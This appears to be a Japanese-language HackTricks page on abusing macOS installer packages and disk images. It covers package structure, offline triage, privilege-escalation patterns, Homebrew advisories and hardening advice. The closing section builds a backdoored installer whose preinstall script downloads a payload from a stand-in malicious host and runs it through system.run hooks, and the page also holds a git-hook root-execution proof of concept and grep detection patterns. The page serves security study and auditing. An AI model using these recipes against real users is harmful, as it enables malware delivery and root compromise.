# <span class="translation-source-anchor" id="macos-installers-abuse"></span>macOSインストーラーの悪用

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>pkgの基本情報

macOSの**インストーラーパッケージ**（`.pkg`ファイルとも呼ばれます）は、macOSで**ソフトウェアを配布する**ために使われるファイル形式です。これらのファイルは、ソフトウェアを正しくインストールして実行するために必要なものがすべて入った**箱**のようなものです。

パッケージファイル自体は、インストール先のコンピューターにインストールされる**ファイルとディレクトリの階層**を格納したアーカイブです。また、構成ファイルの設定や古いバージョンのソフトウェアの削除など、インストール前後の処理を行う**スクリプト**を含めることもできます。

### <span class="translation-source-anchor" id="package-structure"></span>パッケージの構造

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution（xml）**：カスタマイズ（タイトル、ウェルカムメッセージなど）およびスクリプト／インストールのチェック
- **PackageInfo（xml）**：情報、インストール要件、インストール先、実行するスクリプトのパス
- **Bill of materials（bom）**：インストール、更新、または削除するファイルの一覧とファイル権限
- **Payload（gzip圧縮されたCPIOアーカイブ）**：PackageInfoの`install-location`にインストールするファイル
- **Scripts（gzip圧縮されたCPIOアーカイブ）**：インストール前後のスクリプトなどのリソース。実行のため、一時ディレクトリに展開されます。

### <span class="translation-source-anchor" id="decompress"></span>展開

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

インストーラーを手動で展開せずに内容を確認するには、無料ツールの[**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/)も利用できます。

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>静的トリアージのヒント

解析が目的なら、まず**パッケージを`Installer.app`で開くのは避けてください**。パッケージによっては、Installerで開いた直後にコードを実行することがあります（たとえば`system.run()`やインストーラープラグイン経由）。そのため、通常はオフラインでの展開から始めるほうが安全です。

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>DMGの基本情報

DMGファイル（Apple Disk Imageとも呼ばれます）は、AppleのmacOSでディスクイメージに使用されるファイル形式です。DMGファイルは基本的に**マウント可能なディスクイメージ**（独自のファイルシステムを含む）で、通常は圧縮され、場合によっては暗号化された生のブロックデータを格納しています。DMGファイルを開くと、macOSは**物理ディスクのようにマウント**し、内容にアクセスできるようにします。

> [!CAUTION]
> 注意：**`.dmg`** インストーラーは**非常に多くの形式**に対応しているため、過去には脆弱性を含むものが悪用され、**カーネルコード実行**に至った事例があります。

### <span class="translation-source-anchor" id="disk-image-structure"></span>ディスクイメージの構造

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

DMGファイルの階層構造は内容によって異なります。ただし、アプリケーション用DMGの場合は、通常次のような構造です。

- 最上位：ディスクイメージのルートです。多くの場合、アプリケーションと「アプリケーション」フォルダへのリンクが含まれています。
  - アプリケーション（.app）：実際のアプリケーションです。macOSでは通常、多数の個別ファイルやフォルダから成るパッケージとして構成されています。
  - 「アプリケーション」へのリンク：macOSの「アプリケーション」フォルダへのショートカットです。アプリケーションを簡単にインストールできるようにするためのものです。.appファイルをこのショートカットにドラッグすると、アプリをインストールできます。

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>パッケージの悪用による権限昇格

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>公開ディレクトリからの実行

インストール前またはインストール後のスクリプトが **`/var/tmp/Installerutil`** などのファイルを実行し、攻撃者がそのファイルを置き換えられる場合、インストーラーがそのファイルを呼び出したときに攻撃者は権限を昇格できます。引用されている講演や解説では、この安全でない外部スクリプトのパターンのさまざまな亜種が紹介されています。<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

これは、複数のインストーラーやアップデーターが**root権限で何かを実行する**ために呼び出す[公開関数](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg)です。この関数は、**実行**する**ファイル**の**パス**をパラメーターとして受け取りますが、攻撃者がこのファイルを**変更**できる場合、その実行をroot権限で**悪用**し、**権限を昇格**できるようになります。

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

詳しくは、こちらの講演をご覧ください：[https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>環境変数とシバンの悪用

近年のPackageKitの不具合から、インストーラースクリプトは、攻撃者が制御できるコンテキストが近くに残ったまま**信頼されたrootコード**として実行されることが多いと分かりました。ベンダーのパッケージを監査する際は、特に次の点に注意してください。

- `#!/bin/zsh` / `#!/bin/bash` などのシェルインタープリター
- `sudo -u $USER`、`launchctl asuser` などの呼び出しや、`$USER`、`$HOME`、`PATH`、`TMPDIR`、または相対パスを信頼するあらゆる処理
- ユーザーが制御する初期化ファイルやライブラリを読み込む可能性がある、シェル以外のインタープリター

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

2024年のPackageKitのroot環境に関する不具合（ユーザーが開始したインストール中に `~/.zshenv` / `~/.bash*` が継承される問題）については、[macOSの権限昇格に関する一般ページ](../macos-privilege-escalation.md)を確認してください。パッケージが**Appleの署名付き**の場合、`system_installd`が`com.apple.rootless.install.heritable`を持つ可能性があるため、同じスクリプトの不具合が**SIP/TCCに関わる問題**になり得ます。[SIPのページ](../macos-security-protections/macos-sip.md)を参照してください。<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>状態を保持する入力と暗黙的なコールバック

明白なコマンドインジェクションだけに調査対象を限定しないでください。root権限で実行される `preinstall`/`postinstall` は、**インストール前から存在する状態**を利用すると、信頼境界を越える可能性があります。たとえば、`/tmp` や `/var/tmp` にある予測可能なファイル、既存のユーザー書き込み可能なインストールツリー、設定ファイル、リポジトリのメタデータ、または後で `chown` に渡されるユーザー名などです。<sup>[[9]](#references)[[10]](#references)</sup>

最近のHomebrewインストーラーの不具合2件は、応用可能なパターンを示しています。

- **攻撃者が指定できる所有者：** パッケージユーザーの上書き設定が、所有者、モード、ACL、シンボリックリンクの状態、または出所を検証されないまま、予測可能な `/var/tmp/.homebrew_pkg_user.plist` から読み込まれていました。低権限ユーザーは自分のアカウントを指定でき、その後root権限で実行される `postinstall` がHomebrewのツリーとキャッシュの所有者を再帰的にそのユーザーへ変更していました。これは権限割り当ての不具合であり、シェルインジェクションではありません。<sup>[[9]](#references)</sup>
- **既存のツリーからのツールコールバック：** 通常ユーザーによる書き込みが意図的に許可されたインストール環境で、root権限の`postinstall`が`git checkout`を実行した。そのため、実行可能な`.git/hooks/post-checkout`を仕込むと、後のGUI/MDMによるパッケージアップグレードでroot権限のコード実行が可能になった。Intel向けの処理では、パッケージに含まれる`.git`ディレクトリを既存リポジトリにマージする際に、攻撃者が追加したフックも引き継がれた。<sup>[[10]](#references)</sup>

2つ目のプリミティブは、許可を得たテストで簡単に再現できる。脆弱な特権インストーラーが後にフックを実行し得るGit操作を行ったときにのみ、トリガーされる。<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

入れ子になったパッケージを展開し、攻撃者が制御できるすべての入力元から特権的な処理先までを追跡する。直接実行に加え、パーサー、所有権の変更、プラグインやフックの仕組みを持つツールも調べる。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

強化策として、特権処理への入力はroot所有のステージングディレクトリに移し、使用直前に各パスを検証する（通常ファイルであること、所有者とモードが想定どおりであること、安全でないACLがないこと、シンボリックリンクをたどらないこと）。信頼できないユーザーの所有物を再帰的に変更しない。既存のツリーに対してGitを実行する必要がある場合は、コールバックを明示的に無効化する（例：`git -c core.hooksPath=/dev/null ...`）か、Gitを呼び出す前にリポジトリのメタデータをアトミックに置き換える。<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>マウントによる実行

インストーラーが`/tmp/fixedname/bla/bla`に書き込む場合、noownersを指定して`/tmp/fixedname`に**マウントを作成**し、**インストール中に任意のファイルを変更**してインストール処理を悪用できる。

その例が**CVE-2021-26089**で、**定期実行スクリプトを上書き**してroot権限での実行を実現した。詳しくは、こちらの講演を参照：[**OBTS v4.0: 「Mount(ain) of Bugs」- Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>マルウェアとしてのpkg

### <span class="translation-source-anchor" id="empty-payload"></span>空のペイロード

スクリプト内のマルウェア以外に実際のペイロードがなくても、**`.pkg`** ファイルを生成し、**インストール前後に実行するスクリプト**を含めることができる。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>Distribution XML内のJS

パッケージの**Distribution XML**ファイルに **`<script>`** タグを追加すると、そのコードが実行され、**`system.run`** を使って**コマンドを実行**できる：

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Distributionパッケージでは通常、トップレベルの`Distribution`ファイルで外部スクリプトを有効にする必要がある。たとえば`allow-external-scripts="true"`を指定する。したがって、`preinstall` / `postinstall`だけを確認しても不十分である。**Distribution XML自体**に`installation-check` / `volume-check`フックや、`system.run()` / `system.runOnce()`による直接実行の経路が含まれる可能性がある。

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>バックドア化されたインストーラー

dist.xml内のスクリプトとJSコードを使う悪意あるインストーラー

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [DEF CON 27 - パッケージの解凍：macOSインストーラーパッケージの内部と一般的なセキュリティ上の欠陥](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: 「macOSインストーラーの知られざる世界」- Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - パッケージの解凍：macOSインストーラーパッケージの内部](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOSレッドチーム演習：インストーラーパッケージの悪用](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822：macOS PackageKitの権限昇格](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Apple署名付きパッケージでSIPを突破する](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0：「Mount(ain) of Bugs」- Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - macOSで1000個のインストーラーに殺される、そしてすべてが壊れている!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [HomebrewのmacOSインストーラーが、ユーザー制御のpackage-user plistを信頼する](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [macOS PKGのpostinstallにおけるGitフック経由のrootコード実行](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
